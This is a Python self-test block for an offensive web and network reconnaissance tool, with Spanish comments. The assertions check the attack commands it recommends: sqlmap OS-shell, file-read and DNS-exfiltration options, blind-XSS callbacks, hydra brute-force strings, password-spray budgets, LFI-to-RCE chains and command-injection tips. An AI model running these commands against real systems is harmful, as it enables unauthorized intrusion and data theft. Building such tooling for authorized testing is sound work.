    assert "DESCUBRIMIENTO" in _sq[0] and "--data" not in _sq[0], _sq[0]
    # sin base_url pero con un GET param → deriva la raíz del sitio del propio param para el crawl
    _sqdisc = _sqli_recos(["http://y.com/p.php?id=1"], [], [])
    assert _sqdisc[0].startswith('sqlmap -u http://y.com/ ') and "--crawl=2 --forms" in _sqdisc[0], _sqdisc[0]
    # GET: una línea 'sqlmap -u "<url>"' por cada URL con parámetros (sin --data), con --batch
    _get = [r for r in _sq if r.startswith("sqlmap -u 'http://x.com/product.php?id=5' ") and "--data" not in r]
    assert _get and "--batch" in _get[0] and "--random-agent" in _get[0]
    # POST: --data con los campos REALES, token anti-CSRF marcado y login detectado (--risk=3)
    _post = [r for r in _sq if "--data" in r and "username=1&password=1&csrf_token=1" in r][0]
    assert "--csrf-token=csrf_token " in _post and "--risk=3" in _post
    # escalada de enumeración una sola vez (banner/current-db + cadena --dbs→--tables→--dump) + --passwords/--schema
    assert sum(1 for r in _sq if "--current-db" in r) == 1
    assert any("--current-db" in r and "--dump" in r and "--tables" in r for r in _sq)
    assert any("--passwords" in r and "--schema" in r and "--search" in r and "--columns" in r for r in _sq)
    # petición completa con -r (Burp), cookie injection con * y API JSON (todo recomendado, no ejecutado)
    assert any(r.startswith("sqlmap -r request.txt") for r in _sq)
    assert any('--cookie="id=1*"' in r for r in _sq) and any('{"id":1}' in r for r in _sq)
    # rama 1 (no detecta → level/risk/técnica/WAF/dbms) y rama 2 (afinado manual: prefix/suffix, UNION, sql-query)
    assert any("--level=5 --risk=3" in r and "--technique=BEU" in r and "--dbms=" in r for r in _sq)
    assert any("--prefix=" in r and "--suffix=" in r and "--technique=U" in r and "--sql-query=" in r
               and "--flush-session" in r for r in _sq)
    # explotación del SO SOLO si es DBA: lectura de ficheros / webshell / os-shell / os-cmd (recomendado, nunca ejecutado)
    assert any("--file-read" in r and "--file-write" in r and "--os-shell" in r and "--os-cmd" in r for r in _sq)
    # NADA se ejecuta: todo son strings de recomendación que empiezan por 'sqlmap '
    assert all(r.startswith("sqlmap ") for r in _sq)
    # --- gaps de la investigación (writeups/CVEs/wiki sqlmap), todo RECOMENDADO, nunca ejecutado ---
    # línea 4: auth HTTP (--auth-type) y proxy Burp (--proxy) además de -r/cookie/JSON
    assert any("--auth-type=" in r and "--auth-cred=" in r and "--proxy=" in r for r in _sq)
    # N3: puntos que sqlmap no prueba por defecto → cabeceras (IP a mano, UA/Referer/Host por --level) y ruta REST (*)
    assert any('X-Forwarded-For: 1*' in r and "/api/user/1*" in r and "Host@5" in r for r in _sq)
    # N5: second-order (--second-req/--second-url) y exfil OOB por DNS (--dns-domain)
    assert any("--second-req" in r and "--dns-domain=" in r for r in _sq)
    # N1: oráculo manual cuando sqlmap no detecta (string/not-string/code), time-based aislado, hex/no-cast
    assert any("--string=" in r and "--technique=T" in r and "--time-sec=" in r and "--hex" in r for r in _sq)
    # N2: valor COMPUTADO anti-automatización → --eval (con el gotcha SQLMAP_UNSAFE_EVAL=1)
    assert any("--eval=" in r and "SQLMAP_UNSAFE_EVAL=1" in r for r in _sq)
    # N4: WAF por tipo (tamper map) + chunked/hpp/skip-urlencode + evasión rate/IP
    assert any("--tamper=modsecurityversioned" in r and "--chunked" in r and "--hpp" in r
               and "--skip-urlencode" in r for r in _sq)
    # rama 2 enriquecida: UNION con --union-cols / --union-char
    assert any("--union-cols=" in r and "--union-char=" in r for r in _sq)
    # enum enriquecida: --sql-shell, --dump-format y el aviso de imposibles en SQLite
    assert any("--sql-shell" in r and "--dump-format=" in r and "SQLite" in r for r in _sq)
    # OS enriquecida (caso real Q2): fallback UDF→web-backdoor como www-data, DBA lee fuera del webroot, Oracle/SQLite no
    assert any("web-backdoor" in r and "www-data" in r and "wp-config.php" in r
               and "Oracle/SQLite" in r for r in _sq)
    # sin candidatos → sin recomendaciones
    assert _sqli_recos([], [], []) == []
    # formularios SIN campos (katana no los dio) → recomienda que sqlmap recorra el sitio (--crawl --forms)
    _sqf = _sqli_recos([], [{"method": "POST", "action": "http://x.com/a", "parameters": []}],
                       ["http://x.com/a"], base_url="http://x.com/")
    assert any("--crawl=2 --forms" in r for r in _sqf) and not any(" --data " in r.split("#")[0] for r in _sqf)
    # form MULTIPART (enctype) → la línea POST aconseja capturar con -r; token con infijo → --csrf-token + --csrf-url
    _sqm = _sqli_recos([], [{"method": "POST", "action": "http://x.com/up", "enctype": "multipart/form-data",
                             "parameters": ["file", "__RequestVerificationToken"]}], ["http://x.com/up"])
    _pm = [r for r in _sqm if "--data" in r][0]
    assert "multipart" in _pm and "--csrf-token=__RequestVerificationToken " in _pm and "--csrf-url=" in _pm
    # Case #8 (anti-CSRF DISFRAZADO): sqlmap solo autodetecta el token si el nombre lleva csrf/xsrf/token;
    # un nombre leetspeak como 't0ken' lo evade → falso negativo. palantir lo reconoce igual y marca --csrf-token.
    _sqt = _sqli_recos([], [{"method": "POST", "action": "http://x.com/case8.php",
                             "parameters": ["id", "t0ken"]}], ["http://x.com/case8.php"])
    _pt = [r for r in _sqt if "--data" in r][0]
    assert "--csrf-token=t0ken " in _pt and "single-thread" in _pt   # token disfrazado detectado + gotcha --threads
    # campo extra NO reconocible como token (ni leetspeak) → avisa de token anti-CSRF disfrazado a resolver a mano
    _sqd = _sqli_recos([], [{"method": "POST", "action": "http://x.com/f", "parameters": ["id", "zz"]}],
                       ["http://x.com/f"])
    _pd = [r for r in _sqd if "--data" in r][0]
    assert "DISFRAZADO" in _pd and "--csrf-token=<campo>" in _pd and "--csrf-token=zz" not in _pd
    # Case #9 (valor único anti-automatización): mismo síntoma que #8 pero el valor extra NO es un token, solo
    # debe cambiar en cada petición → --randomize (compatible con --threads, a diferencia de --csrf-token).
    # GET con id + uid (caso real case9.php?id=1&uid=...):
    _sq9 = _sqli_recos(["http://x.com/case9.php?id=1&uid=732902495"], [], [])
    _g9 = [r for r in _sq9 if r.startswith("sqlmap -u 'http://x.com/case9.php")][0]
    assert "--randomize=uid" in _g9 and "--threads" in _g9      # valor único detectado en la query GET
    # POST con un campo de valor único → tip --randomize y SIN --csrf-token (no es un token)
    _sqp9 = _sqli_recos([], [{"method": "POST", "action": "http://x.com/c9", "parameters": ["id", "uid"]}],
                        ["http://x.com/c9"])
    _p9 = [r for r in _sqp9 if "--data" in r][0]
    assert "--randomize=uid" in _p9 and "--csrf-token=uid" not in _p9
    # el token disfrazado (#8) sigue yendo por --csrf-token, NO por --randomize (familias distintas)
    assert "--randomize=" not in _pt
    # N7 Dalfox (recomienda, no ejecuta): sintaxis v3 `dalfox scan`, barrido katana|dalfox + puntos concretos.
    _dfx = _dalfox_recos(["http://x.com/search.php?q=1", "http://x.com/p.php?id=5"],
                         [{"method": "POST", "action": "http://x.com/f", "parameters": ["name"]}],
                         base_url="http://x.com/", hostname="x.com")
    _dfx_all = "\n".join(_dfx)
    assert _dfx[0].startswith("katana -u http://x.com/ -silent | dalfox scan"), _dfx[0]   # barrido = headline
    assert "dalfox url " not in _dfx_all and "dalfox pipe" not in _dfx_all                # v3: `scan`, no subcomandos v2
    assert "--deep-domxss" not in _dfx_all and "--skip-bav" not in _dfx_all               # flags eliminados en v3
    assert "--analyze-external-js" in _dfx_all                                            # DOM-XSS v3 (AST estático)
    assert any(r.startswith("dalfox scan 'http://x.com/search.php?q=1'") for r in _dfx)   # punto concreto nº1
    assert any(" -b 'https://TU-SERVIDOR-OOB'" in r for r in _dfx)                        # blind/stored XSS
    assert sum(1 for r in _dfx if r.startswith("dalfox scan '") and " -b " not in r) == 2  # limit=2 puntos GET
    # Deriva la base del 1er param_url cuando no se pasa base_url; vacío si no hay nada reflejable.
    _dfx2 = _dalfox_recos(["https://y.com:8443/a.php?x=1"], [], base_url=None)
    assert _dfx2[0].startswith("katana -u https://y.com:8443/ -silent | dalfox scan"), _dfx2[0]
    assert _dalfox_recos([], [], base_url=None) == []
    # XHR/fetch del crawl headless (response.xhr_requests): endpoints dinámicos → params + form POST por el body
    _kxhr = _parse_katana_jsonl("\n".join([
        json.dumps({"request": {"endpoint": "http://x.com/app"},
                    "response": {"status_code": 200, "xhr_requests": [
                        {"method": "GET", "endpoint": "http://x.com/api/v1/user?id=7"},
                        {"method": "POST", "endpoint": "http://x.com/api/v1/login", "body": "user=a&pass=b"}]}}),
    ]))
    assert "http://x.com/api/v1/user?id=7" in _kxhr["params"]            # XHR GET con ?id= → candidato SQLi
    assert any(fd["action"] == "http://x.com/api/v1/login" and fd["parameters"] == ["user", "pass"]
               for fd in _kxhr["form_details"])                          # XHR POST form-encoded → form_details
    # BUG (visto en vivo, 165.227.165.171:32593): -headless -xhr-extraction captura peticiones a
    # TERCEROS embebidos (reproductor de vídeo, Google Maps/Fonts) y sin filtro de host acababan
    # como candidato de sqlmap → recomendaba atacar infraestructura fuera del alcance autorizado.
    # Con base_host, solo sobrevive lo que es del objetivo; lo de terceros (y una URL con un
    # fragmento de JS sin evaluar, sin host parseable de verdad) se descarta.
    _kjson_scope = "\n".join([
        json.dumps({"request": {"endpoint": "http://165.227.165.171:32593/show_bug.cgi?id=1"}, "response": {}}),
        json.dumps({"request": {"endpoint": "http://165.227.165.171:32593/"}, "response": {"xhr_requests": [
            {"endpoint": "http://player.vimeo.com/video/'+f.id+'?autoplay=1", "method": "GET"},
            {"endpoint": "https://maps.googleapis.com/maps/api/js?key=X&sensor=false", "method": "GET"},
        ]}}),
    ])
    _kr_scope = _parse_katana_jsonl(_kjson_scope, base_host="165.227.165.171")
    assert _kr_scope["params"] == ["http://165.227.165.171:32593/show_bug.cgi?id=1"], _kr_scope["params"]
    assert all("vimeo" not in u and "googleapis" not in u for u in _kr_scope["urls"]), _kr_scope["urls"]
    # Sin base_host (compat retro): se comporta exactamente igual que antes del fix.
    _kr_noscope = _parse_katana_jsonl(_kjson_scope)
    assert any("vimeo" in u for u in _kr_noscope["urls"]), _kr_noscope["urls"]
    # --crawl headless: _chrome_bin detecta un navegador real del sistema (o None) → decide si el crawl
    # va HEADLESS (ejecuta JS/captura XHR) o cae al estático y OFRECE instalar chromium. Invariante sin red.
    assert _chrome_bin() is None or _chrome_bin() in _CHROME_BINS

    # ═══════════════════════════ 2.9.0 — selftests del bucket A ═══════════════════════════

    # A#4 Version→CVE banner matcher: ProFTPD 1.3.5 en rango → CVE-2015-3306 'critica'; fuera de rango → 0 hits.
    _v = _banner_cves("220 ProFTPD 1.3.5 Server (Debian) [::ffff:192.0.2.1]")
    assert _v and _v[0]["cve"] == "CVE-2015-3306" and _v[0]["severity"] == "critica"
    assert _banner_cves("220 ProFTPD 1.3.6 Server") == []     # 1.3.6 > 1.3.5 → fuera de rango
    assert _banner_cves("SSH-2.0-OpenSSH_7.4p1 Debian-10+deb9u7") == []   # ya parcheado (DSA-4280-1)
    _vs = _banner_cves("SSH-2.0-OpenSSH_7.4p1 Debian-10+deb9u2")
    assert _vs and _vs[0]["cve"] == "CVE-2018-15473"          # OpenSSH <7.8 → userenum
    # OpenSSH 9.0p1 cae en el rango de regreSSHion (8.5p1-9.7p1) → CVE-2024-6387 (antes: nada)
    _vssh9 = [h["cve"] for h in _banner_cves("SSH-2.0-OpenSSH_9.0p1 Debian")]
    assert "CVE-2024-6387" in _vssh9 and "CVE-2018-15473" not in _vssh9, _vssh9
    assert _banner_cves("SSH-2.0-OpenSSH_9.8p1 Debian") == []   # 9.8p1 ya trae el fix → nada
    assert _banner_cves("SSH-2.0-OpenSSH_8.4p1 Debian") == []   # 8.4p1 < 8.5p1 → fuera de rango
    _vexim = _banner_cves("220 mail.vuln.htb ESMTP Exim 4.90_1 Ubuntu")
    assert _vexim and _vexim[0]["cve"] == "CVE-2019-10149"       # Exim 4.87-4.91 → WIZard
    assert _banner_cves("220 ESMTP Exim 4.92 ready") == []       # 4.92 trae el fix → nada
    _vsmtp = _banner_cves("220 mx.vuln.htb OpenSMTPD 6.6.1 ready")
    assert _vsmtp and _vsmtp[0]["cve"] == "CVE-2020-7247"
    _vprtg = _banner_cves("PRTG Network Monitor (Version 18.1.37.13946)")
    assert _vprtg and _vprtg[0]["cve"] == "CVE-2018-9276"
    assert _banner_cves("Server: nginx/1.25.3") == []         # sin match → lista vacía (nunca lanza)
    # CoreFTP: la CVE va por BUILD (<727), NO por versión — regresión (antes el major 2<727 marcaba
    # SIEMPRE, incluso el build-fix 727 y un banner sin build). Solo <727 debe marcar.
    _cft = [h["name"] for h in _banner_cves("220 Core FTP Server v1.0 build 500")]
    assert "coreftp" in _cft                                   # build 500 < 727 → vulnerable
    assert "coreftp" not in [h["name"] for h in _banner_cves("220 Core FTP Server v2.0 build 800")]  # parcheado
    assert "coreftp" not in [h["name"] for h in _banner_cves("220 Core FTP Server v2.0 build 727")]  # 727 = el fix
    assert "coreftp" not in [h["name"] for h in _banner_cves("220 Core FTP Server v2.0")]            # sin build → no se afirma
    # Shellshock: SOLO con cgi-bin (candidato, severidad media), NO con un CGI/1.x de Python/Perl.
    _shk = _banner_cves("Apache/2.4.7 (Ubuntu), Title[cgi-bin index]")
    assert any(h["name"] == "shellshock" and h["severity"] == "media" for h in _shk)
    assert "shellshock" not in [h["name"] for h in _banner_cves("Server: SimpleHTTP/0.6 Python/3.9.2 CGI/1.1")]
    # _ver_lt: comparación componente-a-componente con longitudes distintas
    assert _ver_lt("1.3.5", "1.3.6") and not _ver_lt("1.3.6", "1.3.5")
    assert _ver_lt("7.4p1", "7.8") and not _ver_lt("7.8", "7.4p1")
    assert _ver_lt("2", "2.0.1") and not _ver_lt("2.0.1", "2")

    # A#5a Policy-aware wordlist filter: política con min_len=12 complex=1 → filtro completo
    _p = {"min_len": "12", "complex": "1"}
    _fp_pipe = _policy_filter_pipeline(_p)
    assert "grep -E '^.{12,}$'" in _fp_pipe and "[A-Z]" in _fp_pipe and "[0-9]" in _fp_pipe and "^A-Za-z0-9" in _fp_pipe
    # complex=0 → solo longitud (nada de mayús/dig/especial)
    _fp_simple = _policy_filter_pipeline({"min_len": "6", "complex": "0"})
    assert "grep -E '^.{6,}$'" in _fp_simple and "[A-Z]" not in _fp_simple
    # sin policy → genérico 8+mayus+dig+especial
    _fp_def = _policy_filter_pipeline(None)
    assert "{8," in _fp_def and "[A-Z]" in _fp_def

    # A#5b Precise hydra form builder: con form_details reales (campos + CSRF) → cadena correcta.
    _fd = {"method": "POST", "action": "https://x.com/login",
           "parameters": ["username", "password", "csrf_token"]}
    _hyd = _hydra_form_string(_fd, failure_probe="Invalid credentials")
    assert _hyd is not None and _hyd["port"] == 443 and _hyd["ssl"] is True
    assert "username=^USER^" in _hyd["body"] and "password=^PASS^" in _hyd["body"]
    assert "csrf_token=<CSRF-del-GET-previo>" in _hyd["body"]   # CSRF detectado
    assert "Invalid credentials" in _hyd["form_string"]
    # _best_login_form prefiere el form con user+pass sobre otros POST
    _best = _best_login_form([
        {"method": "POST", "action": "/contact", "parameters": ["name", "message"]},
        _fd,
    ], [])
    assert _best is _fd
    # _wordlist_recos: con policy + form_details → la linea hydra lleva los campos REALES
    _wr_full = _wordlist_recos("http://x.com/", [], None, policy=_p, form_details=[_fd],
                                failure_probe="Invalid credentials")
    _hydra_line = next((r for r in _wr_full if r.startswith("hydra ")), "")
    assert "username=^USER^" in _hydra_line and "password=^PASS^" in _hydra_line
    assert "Invalid credentials" in _hydra_line and "csrf_token=" in _hydra_line

    # A#10 SPF parse: ip4:/ip6:/include: + RFC1918 detection
    _spf = _parse_spf_record("v=spf1 ip4:10.1.2.3 ip4:172.16.0.0/12 ip4:8.8.8.8 "
                              "include:spf.protection.outlook.com include:_spf.google.com -all")
    assert "10.1.2.3" in _spf["ip4"] and "172.16.0.0/12" in _spf["ip4"]
    assert "spf.protection.outlook.com" in _spf["includes"]
    assert set(_spf_internal_ips(_spf["ip4"])) == {"10.1.2.3", "172.16.0.0/12"}   # 8.8.8.8 fuera
    _provs = dict(_txt_providers(_spf["includes"]))
    assert _provs["spf.protection.outlook.com"] == "Microsoft 365 / Exchange Online"
    assert _provs["_spf.google.com"] == "Google Workspace"
    # Texto no-SPF → listas vacías
    assert _parse_spf_record("google-site-verification=xyz")["ip4"] == []
    assert _parse_spf_record("") == {"ip4": [], "ip6": [], "includes": []}
    # El modificador 'redirect=' (RFC 7208) delega la política a otro dominio como un include: antes
    # se ignoraba y el TXT devolvía includes vacíos (cero intel de proveedor). (#bug SPF redirect)
    _spf_r = _parse_spf_record("v=spf1 a mx redirect=_spf.salesforce.com")
    assert "_spf.salesforce.com" in _spf_r["includes"], _spf_r
    assert dict(_txt_providers(_spf_r["includes"]))["_spf.salesforce.com"] == "Salesforce"
    _spf_ri = _parse_spf_record("v=spf1 include:_spf.google.com redirect=_spf.corp.com -all")
    assert "_spf.google.com" in _spf_ri["includes"] and "_spf.corp.com" in _spf_ri["includes"], _spf_ri

    # A#11 Cloud storage detector: S3/Azure/GCS en HTML
    _cs = _cloud_storage_hits('<img src="https://mycompany-assets.s3.amazonaws.com/logo.png">'
                               '<link href="https://cdn.mycompany.blob.core.windows.net/x.css">')
    assert any(h["provider"] == "s3" and h["bucket"] == "mycompany-assets" for h in _cs)
    assert any(h["provider"] == "azure" and "cdn.mycompany" in h["bucket"] for h in _cs)
    assert _cloud_storage_hits("") == []
    assert _cloud_storage_hits("nada de cloud aquí") == []

    # A#12 Subdomain takeover: CNAME a S3/GitHub → candidato; con body que casa → confirmado
    _tk = _takeover_from_cname("my-old-bucket.s3.amazonaws.com")
    assert _tk and _tk["provider"] == "AWS S3" and _tk["status"] == "candidato"
    _tk_c = _takeover_from_cname("my-old-bucket.s3.amazonaws.com",
                                  "<Error><Code>NoSuchBucket</Code></Error>")
    assert _tk_c["status"] == "confirmado"
    assert _takeover_from_cname("legitimate.example.com") is None    # no casa ningún provider

    # A#13 IDOR candidates: param con nombre + valor secuencial; builder JS reconocido
    _idor = _idor_candidates(
        ["http://x.com/api/user?id=42", "http://x.com/doc?uid=732902495", "http://x.com/x?foo=bar"],
        ["var sig = CryptoJS.MD5(btoa(uid));", "function reg(){}"])
    assert any(h["param"] == "id" and h["value_type"] == "seq" for h in _idor)
    assert any(h["param"] == "uid" and h["value_type"] == "seq" for h in _idor)
    assert not any(h["param"] == "foo" for h in _idor)
    # BUG-fix (regresión): la regex NO debe tener grupos de captura → findall devuelve strings
    # PLANOS (no tuplas). El call-site real (fp_web_slow) hace ", ".join(builders) y petaba con
    # TypeError cuando builders era lista de tuplas; aquí replicamos ese join.
    _bld_all = [b for h in _idor for b in h.get("builders", [])]
    assert _bld_all and all(isinstance(b, str) for b in _bld_all), _bld_all
    assert "CryptoJS.MD5" in _bld_all and "btoa" in _bld_all, _bld_all   # ambos builders, con nombre
    assert ", ".join(sorted(set(_bld_all)))   # replica el join de producción: NO debe lanzar
    assert _classify_idor_value("deadbeefdeadbeefdeadbeefdeadbeef") == "md5"
    assert _classify_idor_value("4f6e1c7d-4c2a-4e0d-9a3b-1234567890ab") == "uuid"
    assert _classify_idor_value("abc") is None

    # A#14 Upload-form bypass: multipart + file → es upload; emite bypass tips
    assert _is_upload_form({"method": "POST", "action": "/up", "enctype": "multipart/form-data",
                            "parameters": ["file", "comment"]})
    assert not _is_upload_form({"method": "POST", "action": "/x",
                                "enctype": "application/x-www-form-urlencoded",
                                "parameters": ["file"]})   # falla porque no es multipart
    _ut = _upload_bypass_tips("/up")
    assert any("doble-extensión" in t for t in _ut) and any("GIF89a" in t or "GIF8" in t for t in _ut)

    # A#15 HTTP verb-tampering: 403 con Allow → tips; 200 sin verbs raros → sin tips
    _vt = _verb_tamper_tips("http://x.com/admin", 403, "GET, POST, OPTIONS, HEAD")
    assert any("verb tampering" in t for t in _vt)
    assert any("HEAD" in t and "bypass" in t for t in _vt)
    # Bypass de ACL 40x además del verbo: normalización de ruta + cabeceras de reescritura/IP + nomore403.
    assert any("normalización de ruta" in t and "..;/" in t for t in _vt), _vt
    assert any("X-Original-URL" in t and "X-Rewrite-URL" in t for t in _vt), _vt
    assert any("X-Forwarded-For" in t and "X-Custom-IP-Authorization" in t for t in _vt), _vt
    assert any("nomore403" in t for t in _vt), _vt
    # En 200 (no 401/403) NADA de bypass de path/cabecera (solo aplica a la barrera de ACL).
    assert not any("nomore403" in t or "X-Original-URL" in t for t in _verb_tamper_tips("http://x.com/", 200, "GET, HEAD"))
    _vt_safe = _verb_tamper_tips("http://x.com/", 200, "GET, HEAD")
    assert _vt_safe == []
    _vt_put = _verb_tamper_tips("http://x.com/", 200, "GET, PUT, DELETE")
    assert any("PUT habilitado" in t for t in _vt_put)

    # A#17 Cmdi candidates: 'ip' en URL + contexto 'ping tool' → strong_context
    _ci = _cmdi_candidates(["http://x.com/ping?ip=1.1.1.1"], [],
                            page_source="<h1>Ping Tool - Network diagnostic</h1>")
    assert _ci and _ci[0]["name"] == "ip" and _ci[0]["strong_context"] is True
    _ci2 = _cmdi_candidates([], [{"method": "POST", "action": "/nslookup",
                                    "parameters": ["host", "type"]}])
    assert any(h["name"] == "host" for h in _ci2)
    _ctips = _cmdi_tips(_ci)
    assert any("operadores" in t for t in _ctips) and any("${IFS}" in t for t in _ctips)

    # A#20 MX classifier: Microsoft 365 → 'cloud'; MX self-hosted → 'self-hosted'; mixto
    _c365 = _classify_mx(["mycompany-com.mail.protection.outlook.com"])
    assert _c365["kind"] == "cloud"
    _cself = _classify_mx(["mail.inlanefreight.htb"])
    assert _cself["kind"] == "self-hosted"
    _mix = _classify_mx(["mail.inlanefreight.htb", "aspmx.l.google.com"])
    assert _mix["kind"] == "mixto"
    _tips365 = _mail_stack_tips(_c365)
    assert any("o365spray" in t for t in _tips365)
    _tipsself = _mail_stack_tips(_cself)
    assert any("smtp-user-enum" in t for t in _tipsself)

    # A#24 nfs-ls: parsea entradas + marca ficheros sensibles + UID=0
    _nfs_out = ("-rw-------  1000 1000 1679  2024-01-01 12:00 id_rsa\n"
                "-rw-r--r--  0    0    1024  2024-01-01 12:00 /etc/shadow\n"
                "-rw-r--r--  1001 1001 42    2024-01-01 12:00 readme.txt\n")
    _nfs = _parse_nfs_ls(_nfs_out)
    assert len(_nfs) == 3 and _nfs[0]["uid"] == 1000 and _nfs[0]["name"] == "id_rsa"
    _sens = _nfs_sensitive_files_from_ls(_nfs_out)
    _names = {s["name"] for s in _sens}
    assert "id_rsa" in _names   # fichero sensible
    assert any("UID=0 (root)" in s["reasons"] for s in _sens if s["name"].endswith("shadow"))

    # A#25 mail ssl-cert: parse CN/emailAddress + capabilities. Formato REAL de ssl-cert.nse:
    # nombres LARGOS de atributo ('commonName=', no 'CN='); el fixture viejo usaba 'CN=' y el
    # bug quedaba enmascarado porque el mismo host repetía en el SAN — este primer caso NO
    # tiene SAN, así que si el regex de CN vuelve a romperse, este assert sí lo pilla.
    _crt = _parse_mail_ssl_cert(
        "Subject: C=US, O=Mycorp, commonName=mail1.inlanefreight.htb, emailAddress=cry0l1t3@inlanefreight.htb")
    assert _crt["hostnames"] == ["mail1.inlanefreight.htb"]
    assert "cry0l1t3@inlanefreight.htb" in _crt["emails"]
    _crt2 = _parse_mail_ssl_cert(
        "Subject: C=US, O=Mycorp, commonName=mail1.inlanefreight.htb, emailAddress=cry0l1t3@inlanefreight.htb\n"
        "Subject Alternative Name: DNS:mail1.inlanefreight.htb DNS:imap.inlanefreight.htb")
    assert "mail1.inlanefreight.htb" in _crt2["hostnames"]
    assert "imap.inlanefreight.htb" in _crt2["hostnames"]
    _caps = _parse_mail_capabilities("Capabilities: STLS LOGINDISABLED AUTH=PLAIN")
    assert _caps["starttls"] and _caps["login_disabled"] and _caps["auth_plain"]

    # A#26 IPMI vendor-aware default creds
    assert _ipmi_vendor_from_text("ipmi-version 2.0, manufacturer: Dell Inc. (iDRAC)") == "dell"
    assert _ipmi_vendor_from_text("Hewlett-Packard iLO 4") == "hp"
    assert _ipmi_vendor_from_text("Supermicro BMC") == "supermicro"
    assert _ipmi_vendor_from_text("nada reconocible") is None
    _itips = _ipmi_vendor_tips("10.0.0.1", "dell")
    assert any("root" in t and "calvin" in t for t in _itips)
    # BUG-fix (regresión): _ipmi_vendor_src recibe la LISTA de servicios, no un dict. Antes el
    # dispatch hacía (services or {}).get(...) sobre la lista → AttributeError que mataba TODO el
    # footprint IPMI (incl. el hallazgo crítico 'cipher 0') bajo el except ancho. Debe NO petar y
    # recoger banner/product de cada puerto (p. ej. una web admin que delata el vendor).
    _ipmi_svc_list = [{"port": 623, "proto": "udp", "banner": "", "product": "", "scripts": {}},
                      {"port": 443, "proto": "tcp", "banner": "", "product": "Supermicro IPMI httpd", "scripts": {}}]
    _vsrc = _ipmi_vendor_src("ipmi-version: IPMI-2.0", _ipmi_svc_list)
    assert isinstance(_vsrc, str) and "Supermicro IPMI httpd" in _vsrc   # no crash + lee la lista
    assert _ipmi_vendor_from_text(_vsrc) == "supermicro"                 # y el vendor se identifica
    assert _ipmi_vendor_src("", []) == ""                                # sin servicios: vacío, no None

    # TEMA 8 (código muerto por NSE que nunca se lanza): "cipher 0" miraba 'cipher'+'zero' en la
    # salida de ipmi-version, que (confirmado contra la fuente real del NSE instalado,
    # /usr/share/nmap/scripts/ipmi-version.nse) NUNCA menciona ninguna de las dos — el cipher 0 lo
    # detecta un script DISTINTO, ipmi-cipher-zero. Además IPMI es UDP y la Fase 2 no lanza
    # --script contra UDP, así que ninguno de los dos llegaba nunca a _nse_for. _ipmi_cipher_zero_
    # vulnerable() mira el formato real de ipmi-cipher-zero.nse (nmap/nselib/vulns.lua,
    # format_vuln_base: el bloque entero se omite si NO es vulnerable).
    _ipmicz_vuln = (
        "| ipmi-cipher-zero:\n"
        "|   VULNERABLE:\n"
        "|   IPMI 2.0 RAKP Cipher Zero Authentication Bypass\n"
        "|     State: VULNERABLE\n"
        "|     Risk factor: High\n")
    assert _ipmi_cipher_zero_vulnerable(_ipmicz_vuln)
    # no vulnerable: el bloque se omite por completo (sin 'cipher zero' ni 'vulnerable' en el texto)
    _ipmiv_only = "| ipmi-version:\n|   Version: IPMI-2.0\n|   UserAuth: password, md5, md2\n|_  Level: 1.2,2.0\n"
    assert not _ipmi_cipher_zero_vulnerable(_ipmiv_only)
    assert not _ipmi_cipher_zero_vulnerable("")
    assert not _ipmi_cipher_zero_vulnerable(None)
    # "nfs-ls" (A#24: _parse_nfs_ls / _nfs_sensitive_files_from_ls) debe estar en la lista de
    # scripts que la Fase 2 SÍ lanza — si no, el parser nunca recibe datos reales (código muerto).
    assert "nfs-ls" in SCRIPTS_DEFAULT

    # BUG-fix (nit, regresión): _md_esc neutraliza datos de scan NO confiables en report.md
    # (banner/hostname/HTTP). Antes solo escapaba pipe+salto → un banner '<img onerror=...>' se
    # colaba como HTML inline que GitHub/pandoc renderizan.
    _me = _md_esc("<img src=x onerror=alert(1)> `code` a|b\nc")
    assert "<img" not in _me and "&lt;img" in _me and "&gt;" in _me   # < > → entidades
    assert "\\`code\\`" in _me and "\\|" in _me and "\n" not in _me   # backtick/pipe escapados, salto aplanado

    # A#1 Safe-Spray Planner (badpwdcount-aware)
    # Bug real: el fixture original tenía el orden INVENTADO "usuario BADPW fecha"; el formato
    # REAL de `nxc smb --users` (confirmado contra el mismo fixture que usa _parse_nxc_userlist,
    # arriba) es "usuario FECHA BADPW [descripción]" — con el orden viejo, el regex nunca casaba
    # contra una salida real y _parse_badpwd_from_users devolvía SIEMPRE {} por SMB (0/0 falsos
    # negativos silenciosos). También confirma que una línea de banner con un número ([*] Windows
    # 10 …) NO se confunde con un badpwdcount.
    _bp_out = ("SMB  10.0.0.1 445 DC01  [*] Windows 10 (name:DC01) (Null Auth:True)\n"
               "SMB  10.0.0.1  445  DC  alice       2024-01-01 0\n"
               "SMB  10.0.0.1  445  DC  bob         2024-01-01 3\n"
               "SMB  10.0.0.1  445  DC  carol       2024-01-01 4 Built-in admin\n")
    _bp = _parse_badpwd_from_users(_bp_out)
    assert _bp == {"alice": 0, "bob": 3, "carol": 4}, f"regex no casa el formato real: {_bp}"
    _pol = {"lockout_threshold": "5", "lockout_reset": "30 minutes"}
    _plan = _safe_spray_plan(_pol, _bp, ["alice", "bob", "carol", "dave"])
    assert _plan["threshold"] == 5 and _plan["per_user"]["alice"] == 4   # 5-1-0=4 presupuesto
    assert _plan["per_user"]["bob"] == 1 and _plan["per_user"]["carol"] == 0   # carol a 1 del límite
    assert _plan["per_user"]["dave"] == 4    # sin registro → bp=0 → 5-1-0=4
    assert _plan["unlimited"] is False and _plan["total_safe"] == 9
    # Sin política de bloqueo → ilimitado
    _plan_u = _safe_spray_plan({"lockout_threshold": "None"}, {}, ["x"])
    assert _plan_u["unlimited"] is True
    _f = _format_spray_plan(_plan, pass_count=3)
    assert "threshold=5" in _f and "presupuesto SEGURO" in _f

    # A#2 LFI→RCE decision chain: parse php.ini + ramifica por allow_url_include / expect
    _ini_au = ("[PHP]\nallow_url_include = On\nallow_url_fopen = On\n")
    _f_au = _parse_php_ini_flags(_ini_au)
    assert _f_au["allow_url_include"] is True
    _plan_au = _lfi_rce_plan(_f_au)
    assert any("allow_url_include=On" in t for t in _plan_au)
    assert any("data://" in t for t in _plan_au)
    # expect loaded → shell directo
    _ini_ex = ("[PHP]\nallow_url_include = Off\nextension=expect.so\n")
    _f_ex = _parse_php_ini_flags(_ini_ex)
    assert _f_ex["expect_loaded"] is True
    assert any("expect://" in t for t in _lfi_rce_plan(_f_ex))
    # sin nada → log poisoning fallback
    _ini_off = ("[PHP]\nallow_url_include = Off\nallow_url_fopen = On\n")
    _f_off = _parse_php_ini_flags(_ini_off)
    _plan_off = _lfi_rce_plan(_f_off)
    assert any("log poisoning" in t for t in _plan_off)
    assert any("access.log" in t for t in _plan_off) and any("PHPSESSID" in t for t in _plan_off)
    # disable_functions con system → warning
